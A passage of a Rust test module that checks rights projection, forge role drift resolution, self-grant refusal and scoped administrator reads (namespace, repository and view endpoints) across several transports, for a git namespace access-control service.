    // Bob made a namespace admin as well: still sent as the owner he is.
    ok(&grant(&f, &f.admin, &f.bob.did, "git.ns.admin", "github.com/acme").await);
    super::bridge::project_roles(&f.vtc.state, true)
        .await
        .unwrap();
    let jobs = role_jobs(&f).await;
    assert!(jobs.iter().all(|j| j.get("repo").is_some()));
    let job = &current_role_job(&f).await;
    assert_eq!(
        desired_right(job, &f.bob.did).as_deref(),
        Some("git.repo.own")
    );
    assert_eq!(
        desired_right(job, &f.admin.did).as_deref(),
        Some("git.ns.admin")
    );
    // One entry per account.
    let n = job["desiredRoles"].as_array().unwrap().len();
    assert_eq!(n, 2, "{job}");
}

#[tokio::test]
async fn a_namespace_commit_right_is_projected_as_commit_sign() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.commit.sign",
        "github.com/acme",
    )
    .await);
    let _ = ns;
    assert_eq!(
        projected(&f, &f.carol.did).await.as_deref(),
        Some("git.commit.sign")
    );
}

fn carol_is_admin_acct() -> Value {
    carol_acct()
}

/// The latest `desiredRoles` right for `did` on `widgets`, after a forced
/// projection.
async fn projected(f: &Fixture, did: &str) -> Option<String> {
    super::bridge::project_roles(&f.vtc.state, true)
        .await
        .unwrap();
    desired_right(&current_role_job(f).await, did)
}

/// The one queued `projectRoles` job for `widgets` that a newer one has not
/// superseded (jobs queued in the same instant do not sort by age).
async fn current_role_job(f: &Fixture) -> Value {
    let open: Vec<Value> = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .filter(|j| {
            j.kind == super::bridge::JobKind::ProjectRoles
                && j.state == super::bridge::JobState::Pending
                && j.payload["repo"] == RES
        })
        .map(|j| j.payload)
        .collect();
    assert_eq!(open.len(), 1, "{open:?}");
    open.into_iter().next().unwrap()
}

#[tokio::test]
async fn an_admin_whose_own_is_revoked_falls_back_to_no_role() {
    // Carol (account linked by the fixture) is a namespace admin; the
    // community administrator makes her an explicit owner too, then revokes
    // it. (Not a self-grant: whether an admin may grant themselves `own` is
    // a separate question.)
    let (f, _ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    ok(&grant(&f, &f.admin, &f.carol.did, "git.repo.own", RES).await);
    assert_eq!(
        projected(&f, &f.carol.did).await.as_deref(),
        Some("git.repo.own")
    );
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.repo.own", "resource": RES }),
    )
    .await);
    assert_eq!(
        projected(&f, &f.carol.did).await.as_deref(),
        Some("git.ns.admin")
    );
}

#[tokio::test]
async fn an_admin_whose_own_lapses_falls_back_to_no_role() {
    let (f, _ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    ok(&grant(&f, &f.admin, &f.carol.did, "git.repo.own", RES).await);
    // Lapsed, unswept.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let scope = Scope::Repo(snap.repo_at(RES).unwrap().id.clone());
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    for r in set.rows.iter_mut().filter(|r| r.subject == f.carol.did) {
        r.expires_at = Some(vti_rooms::clock::parse_rfc3339("2020-01-01T00:00:00Z").unwrap());
    }
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    assert_eq!(
        projected(&f, &f.carol.did).await.as_deref(),
        Some("git.ns.admin")
    );
}

#[tokio::test]
async fn a_departed_admin_is_not_projected() {
    let (f, _ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    assert_eq!(
        projected(&f, &f.carol.did).await.as_deref(),
        Some("git.ns.admin")
    );
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.carol.did)
        .await
        .unwrap();
    assert!(super::lifecycle::sweep(&f.vtc.state).await.unwrap());
    assert_eq!(projected(&f, &f.carol.did).await, None);
}

#[tokio::test]
async fn a_forge_role_held_by_a_namespace_admin_can_be_reverted() {
    let (f, ns) = drift_fixture(json!([])).await;
    link_account(&f, &ns, &f.admin, "5550777", "admin-a").await;
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": admin_acct(), "observed": "admin" }]),
    )
    .await;
    ok(&resolve(
        &f,
        &f.admin,
        json!({ "type": "roleAdded", "account": admin_acct(), "observed": "admin" }),
        "revert",
    )
    .await);
    let sent = f.bridge.jobs.lock().unwrap().clone();
    let job = sent
        .iter()
        .map(|(_, p)| p)
        .find(|p| p.get("removeAccounts").is_some())
        .expect("a projectRoles job with removeAccounts");
    assert_eq!(job["removeAccounts"], json!([admin_acct()]));
    // Still in the complete projection, at no role: 0.4 lets both lists
    // name an account listed at git.ns.admin.
    assert_eq!(
        desired_right(job, &f.admin.did).as_deref(),
        Some("git.ns.admin"),
        "{job}"
    );
}

#[tokio::test]
async fn a_revert_is_refused_for_an_admin_who_is_also_an_explicit_owner() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    ok(&grant(&f, &f.admin, &f.carol.did, "git.repo.own", RES).await);
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "write" }]),
    )
    .await;
    let out = resolve(
        &f,
        &f.admin,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "write" }),
        "revert",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notRevertible");
}

/// #1729's "a namespace admin adopts their own forge admin role", under
/// drift/resolve 0.3: step 6 refuses the self-adoption of `own`, and another
/// community administrator adopts it for them, after which it is projected.
#[tokio::test]
async fn a_namespace_admins_own_forge_admin_role_is_adopted_by_someone_else() {
    let (f, ns) = drift_fixture(json!([])).await;
    link_account(&f, &ns, &f.admin, "5550777", "admin-a").await;
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": admin_acct(), "observed": "admin" }]),
    )
    .await;
    let sel = json!({ "type": "roleAdded", "account": admin_acct(), "observed": "admin" });
    let out = resolve_naming(&f, &f.admin, sel.clone(), "adopt", Some(&f.admin.did)).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    ok(&grant(&f, &f.admin, &dana.did, "git.ns.admin", "github.com/acme").await);
    let body = ok(&resolve_naming(&f, &dana, sel, "adopt", Some(&f.admin.did)).await);
    assert_eq!(body["right"]["subject"], json!(f.admin.did));
    assert_eq!(body["right"]["right"], "git.repo.own");
    // Now recorded in their own name, it is projected.
    assert_eq!(
        projected(&f, &f.admin.did).await.as_deref(),
        Some("git.repo.own")
    );
}

#[tokio::test]
async fn someone_else_adopts_a_namespace_admins_forge_admin_role() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": carol_is_admin_acct(), "observed": "admin" }]),
    )
    .await;
    // Bob owns `widgets`, but an owner-level adoption is elevated: under the
    // default configuration a community administrator does it.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_is_admin_acct(), "observed": "admin" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    let body = ok(&resolve(
        &f,
        &f.admin,
        json!({ "type": "roleAdded", "account": carol_is_admin_acct(), "observed": "admin" }),
        "adopt",
    )
    .await);
    assert_eq!(body["right"]["subject"], json!(f.carol.did));
    assert_eq!(body["right"]["right"], "git.repo.own");
    assert_eq!(body["right"]["grantedBy"], json!(f.admin.did));
}

/// #1729's implied-rights comparison, under drift/resolve 0.3: step 5
/// compares a `roleChanged` with the *projected* right, so for a namespace
/// admin holding `maintain` a forge `admin` is a raise, not `notAdoptable` —
/// and adopting it for oneself is refused by step 6.
#[tokio::test]
async fn a_role_change_is_measured_against_the_projected_right_as_drift_resolve_0_3_says() {
    let (f, ns) = drift_fixture(json!([])).await;
    link_account(&f, &ns, &f.admin, "5550777", "admin-a").await;
    ok(&grant(&f, &f.bob, &f.admin.did, "git.repo.maintain", RES).await);
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleChanged", "resource": RES, "account": admin_acct(), "expected": "maintain", "observed": "admin" }]),
    )
    .await;
    let out = resolve_naming(
        &f,
        &f.admin,
        json!({ "type": "roleChanged", "account": admin_acct(), "observed": "admin" }),
        "adopt",
        Some(&f.admin.did),
    )
    .await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
}

// ── the administrator's reads: view/0.6, namespace/list/0.2, repo/list/0.2 ──
//
// Each runs through the spine as each transport hands it in: REST (the
// holder proven by the proof alone), and DIDComm and TSP (the sender claimed
// by the envelope, bound to the proof by the spine).

use super::admin_reads::{namespace_list, repo_list, view_wire};
use crate::join::JoinTransport;

const TRANSPORTS: [JoinTransport; 3] = [
    JoinTransport::Rest,
    JoinTransport::DIDComm,
    JoinTransport::Tsp,
];

fn ctx_for(transport: JoinTransport, who: &Party) -> JoinAuthCtx {
    match transport {
        JoinTransport::Rest => JoinAuthCtx::rest(),
        _ => JoinAuthCtx {
            transport,
            sender_did: Some(who.did.clone()),
            verified_signer: None,
        },
    }
}

/// `payload` as `type_uri`, signed by `who` (or not), over `transport`.
async fn read_over(
    f: &Fixture,
    transport: JoinTransport,
    who: &Party,
    type_uri: &str,
    payload: Value,
    signed: bool,
) -> TrustTaskOutcome {
    let mut doc: TrustTask<Value> =
        vta_sdk::trust_task_sign::build_unsigned(type_uri, payload, &who.did, TEST_VTC_DID)
            .unwrap();
    if signed {
        let key =
            vta_sdk::trust_task_sign::HolderKey::from_did_key(&who.did, &who.secret_multibase)
                .unwrap();
        vta_sdk::trust_task_sign::sign_in_place_with(&mut doc, &key)
            .await
            .unwrap();
    }
    let body = serde_json::to_vec(&doc).unwrap();
    dispatch_trust_task_core(&f.vtc.state, &ctx_for(transport, who), &body).await
}

/// Two namespaces: `github.com/acme`, where Carol is an admin beside the
/// community administrator and owns its one repository; and
/// `github.com/other`, which only the community administrator administers,
/// and whose one repository Bob owns. Bob also holds a commit right in `acme`,
/// and administers nothing: owning is not administering. Returns
/// `(acme, other)`.
async fn two_namespaces(f: &Fixture) -> (String, String) {
    let acme = bind_manual(f).await;
    let other = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "other", "mode": "manual" }),
    )
    .await)["namespace"]["id"]
        .as_str()
        .unwrap()
        .to_string();
    ok(&grant(f, &f.admin, &f.carol.did, "git.ns.admin", "github.com/acme").await);
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": acme, "name": "widgets", "visibility": "public", "owners": [f.carol.did] }),
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": other, "name": "hidden", "visibility": "private", "owners": [f.bob.did] }),
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.carol,
        "right/grant",
        json!({ "subject": f.bob.did, "right": "git.commit.sign",
                "resource": "github.com/acme/widgets", "reason": "release help" }),
    )
    .await);
    (acme, other)
}

/// `key` of every entry in `list`, sorted: `view` promises no order.
fn resources(v: &Value, list: &str, key: &str) -> Vec<String> {
    let mut out: Vec<String> = v[list]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x[key].as_str().unwrap().to_string())
        .collect();
    out.sort();
    out
}

// `git-ns/namespace/list/0.1`

#[tokio::test]
async fn namespace_list_answers_each_administrator_the_namespaces_they_administer() {
    for t in TRANSPORTS {
        let f = fixture().await;
        let (acme, _) = two_namespaces(&f).await;
        let all = ok(&read_over(
            &f,
            t,
            &f.admin,
            <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await);
        assert_eq!(
            resources(&all, "namespaces", "resource"),
            ["github.com/acme", "github.com/other"],
            "{t:?}: a community administrator sees every namespace"
        );
        let acme_row = &all["namespaces"][0];
        assert_eq!(acme_row["id"], acme.as_str());
        assert_eq!(acme_row["repoCount"], 1);
        assert_eq!(acme_row["headless"], false);
        assert!(
            acme_row["admins"]
                .as_array()
                .unwrap()
                .contains(&json!(f.carol.did))
        );
        assert_eq!(
            acme_row["forgeStatus"],
            Value::Null,
            "nothing reported, nothing shown"
        );

        let mine = ok(&read_over(
            &f,
            t,
            &f.carol,
            <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await);
        assert_eq!(
            resources(&mine, "namespaces", "resource"),
            ["github.com/acme"],
            "{t:?}: a namespace admin sees their own namespace and nothing else"
        );
        let one = ok(&read_over(
            &f,
            t,
            &f.carol,
            <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({ "namespace": acme }),
            true,
        )
        .await);
        assert_eq!(
            resources(&one, "namespaces", "id"),
            [acme.as_str()],
            "{t:?}"
        );
    }
}

#[tokio::test]
async fn namespace_list_refuses_a_caller_who_administers_nothing() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        // Bob holds a commit right, and a stranger nothing at all.
        for who in [&f.bob, &f.stranger] {
            let out = read_over(
                &f,
                t,
                who,
                <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
                json!({}),
                true,
            )
            .await;
            assert_eq!(
                code(&out),
                namespace_list::error_codes::NOT_ADMINISTRATOR.code,
                "{t:?}"
            );
        }
    }
}

#[tokio::test]
async fn namespace_list_refuses_a_namespace_admin_outside_their_namespace() {
    for t in TRANSPORTS {
        let f = fixture().await;
        let (_, other) = two_namespaces(&f).await;
        for named in [other.as_str(), "ns_does_not_exist"] {
            let out = read_over(
                &f,
                t,
                &f.carol,
                <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
                json!({ "namespace": named }),
                true,
            )
            .await;
            assert_eq!(
                code(&out),
                namespace_list::error_codes::NOT_ADMINISTRATOR.code,
                "{t:?}: {named} — an unknown namespace is answered as one not administered"
            );
        }
    }
}

#[tokio::test]
async fn namespace_list_refuses_an_unsigned_document() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let out = read_over(
            &f,
            t,
            &f.admin,
            <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            false,
        )
        .await;
        assert_eq!(code(&out), "proofRequired", "{t:?}");
    }
}

// `git-ns/repo/list/0.1`

#[tokio::test]
async fn repo_list_answers_each_administrator_the_repositories_they_administer() {
    for t in TRANSPORTS {
        let f = fixture().await;
        let (acme, other) = two_namespaces(&f).await;
        let all = ok(&read_over(
            &f,
            t,
            &f.admin,
            <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await);
        assert_eq!(
            resources(&all, "repos", "resource"),
            ["github.com/acme/widgets", "github.com/other/hidden"],
            "{t:?}"
        );
        let widgets = &all["repos"][0];
        assert_eq!(widgets["namespace"], acme.as_str());
        assert_eq!(
            widgets["committers"], 1,
            "{t:?}: Bob's commit right is counted"
        );
        assert_eq!(widgets["steps"], json!([]));

        let mine = ok(&read_over(
            &f,
            t,
            &f.carol,
            <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await);
        assert_eq!(
            resources(&mine, "repos", "resource"),
            ["github.com/acme/widgets"],
            "{t:?}"
        );

        let one = ok(&read_over(
            &f,
            t,
            &f.admin,
            <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({ "namespace": other }),
            true,
        )
        .await);
        assert_eq!(
            resources(&one, "repos", "resource"),
            ["github.com/other/hidden"],
            "{t:?}"
        );
    }
}

#[tokio::test]
async fn repo_list_refuses_a_caller_who_administers_nothing() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        for who in [&f.bob, &f.stranger] {
            let out = read_over(
                &f,
                t,
                who,
                <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
                json!({}),
                true,
            )
            .await;
            assert_eq!(
                code(&out),
                repo_list::error_codes::NOT_ADMINISTRATOR.code,
                "{t:?}"
            );
        }
    }
}

#[tokio::test]
async fn repo_list_refuses_a_namespace_admin_outside_their_namespace() {
    for t in TRANSPORTS {
        let f = fixture().await;
        let (_, other) = two_namespaces(&f).await;
        let out = read_over(
            &f,
            t,
            &f.carol,
            <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({ "namespace": other }),
            true,
        )
        .await;
        assert_eq!(
            code(&out),
            repo_list::error_codes::NOT_ADMINISTRATOR.code,
            "{t:?}"
        );
    }
}

#[tokio::test]
async fn repo_list_refuses_an_unsigned_document() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let out = read_over(
            &f,
            t,
            &f.admin,
            <repo_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            false,
        )
        .await;
        assert_eq!(code(&out), "proofRequired", "{t:?}");
    }
}

// `git-ns/view/0.5`

#[tokio::test]
async fn view_0_5_administrator_scope_answers_every_record_and_reason_in_the_administered_namespaces()
 {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let admin_scope = json!({ "scope": "administrator" });
        let all = ok(&read_over(
            &f,
            t,
            &f.admin,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            admin_scope.clone(),
            true,
        )
        .await);
        assert_eq!(
            resources(&all, "repos", "resource"),
            ["github.com/acme/widgets", "github.com/other/hidden"],
            "{t:?}"
        );
        let bobs = all["rights"]
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["subject"] == f.bob.did.as_str() && r["right"] == "git.commit.sign")
            .expect("Bob's grant is listed");
        assert_eq!(
            bobs["reason"], "release help",
            "{t:?}: reasons go to administrators"
        );

        let carols = ok(&read_over(
            &f,
            t,
            &f.carol,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            admin_scope,
            true,
        )
        .await);
        let ns: Vec<String> = carols["namespaces"]
            .as_array()
            .unwrap()
            .iter()
            .map(|n| n["owner"].as_str().unwrap().to_string())
            .collect();
        assert_eq!(
            ns,
            ["acme"],
            "{t:?}: a namespace admin's administrator read is their own"
        );
        assert_eq!(
            resources(&carols, "repos", "resource"),
            ["github.com/acme/widgets"]
        );
        assert!(
            carols["rights"]
                .as_array()
                .unwrap()
                .iter()
                .all(|r| r["resource"]
                    .as_str()
                    .unwrap()
                    .starts_with("github.com/acme")),
            "{t:?}: nothing of `other` reaches Carol"
        );

        // The default scope is 0.4's member view, unchanged.
        let member = ok(&read_over(
            &f,
            t,
            &f.bob,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await);
        assert_eq!(member["accounts"], json!([]));
    }
}

#[tokio::test]
async fn view_0_5_administrator_scope_refuses_a_member_who_administers_nothing() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let out = read_over(
            &f,
            t,
            &f.bob,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({ "scope": "administrator" }),
            true,
        )
        .await;
        assert_eq!(
            code(&out),
            view_wire::error_codes::NOT_ADMINISTRATOR.code,
            "{t:?}"
        );
        // A non-member has no view at all.
        let out = read_over(
            &f,
            t,
            &f.stranger,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({}),
            true,
        )
        .await;
        assert_eq!(code(&out), "permissionDenied", "{t:?}");
    }
}

#[tokio::test]
async fn view_0_5_administrator_scope_refuses_a_namespace_admin_outside_their_namespace() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        for resource in [
            "github.com/other",
            "github.com/other/hidden",
            "github.com/nobody",
        ] {
            let out = read_over(
                &f,
                t,
                &f.carol,
                <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
                json!({ "scope": "administrator", "resource": resource }),
                true,
            )
            .await;
            assert_eq!(
                code(&out),
                view_wire::error_codes::NOT_ADMINISTRATOR.code,
                "{t:?}: {resource}"
            );
        }
    }
}

#[tokio::test]
async fn view_0_5_refuses_an_unsigned_document() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let out = read_over(
            &f,
            t,
            &f.admin,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            json!({ "scope": "administrator" }),
            false,
        )
        .await;
        assert_eq!(code(&out), "proofRequired", "{t:?}");
    }
}

/// `breakGlass: true` narrows to the break-glass records — and the namespaces
/// holding them — and is shown to every administrator of the namespace: the
/// community administrator and Carol, who holds `git.ns.admin` there.
#[tokio::test]
async fn view_0_5_break_glass_lists_only_break_glass_records_to_their_administrators() {
    for t in TRANSPORTS {
        let f = fixture().await;
        two_namespaces(&f).await;
        let dana = Party::new();
        seed_acl(&f.vtc.state, &dana.did, VtcRole::Member).await;
        ok(&grant(&f, &f.admin, &dana.did, "git.ns.admin", "github.com/acme").await);
        ok(&break_glass(&f, &dana, "git.repo.create", "github.com/acme").await);
        let q = json!({ "scope": "administrator", "breakGlass": true });
        for who in [&f.admin, &f.carol] {
            let v = ok(&read_over(
                &f,
                t,
                who,
                <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
                q.clone(),
                true,
            )
            .await);
            let rights = v["rights"].as_array().unwrap();
            assert_eq!(rights.len(), 1, "{t:?}: {rights:?}");
            assert_eq!(rights[0]["subject"], dana.did.as_str());
            assert!(rights[0]["breakGlass"]["ratifiedBy"].is_null());
            assert_eq!(v["namespaces"].as_array().unwrap().len(), 1, "{t:?}");
            assert_eq!(v["repos"], json!([]), "{t:?}: the record is namespace-wide");
        }
        let out = read_over(
            &f,
            t,
            &f.bob,
            <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
            q,
            true,
        )
        .await;
        assert_eq!(
            code(&out),
            view_wire::error_codes::NOT_ADMINISTRATOR.code,
            "{t:?}"
        );
    }
}

/// A console key acts as the administrator who delegated it, as it does for
/// the family's changes.
#[tokio::test]
async fn namespace_list_signed_by_a_console_key_answers_its_administrator() {
    let f = fixture().await;
    two_namespaces(&f).await;
    let console = Party::new();
    crate::acl::console_key::store_delegation(
        &f.vtc.state.console_keys_ks,
        &crate::acl::console_key::ConsoleKeyDelegation {
            console_did: console.did.clone(),
            admin_did: f.carol.did.clone(),
            scope: crate::acl::console_key::DelegationScope::Console,
            label: None,
            created_at: std::time::SystemTime::now(),
            expires_at: crate::clock::add(std::time::SystemTime::now(), crate::clock::days(1)),
            last_used_at: None,
            revoked_at: None,
            revoked_by: None,
        },
    )
    .await
    .unwrap();
    let v = ok(&read_over(
        &f,
        JoinTransport::Rest,
        &console,
        <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
        json!({}),
        true,
    )
    .await);
    assert_eq!(resources(&v, "namespaces", "resource"), ["github.com/acme"]);
}

mod break_glass_queue;
mod c3;
mod pr_gate;
mod single_admin;
mod suspension;
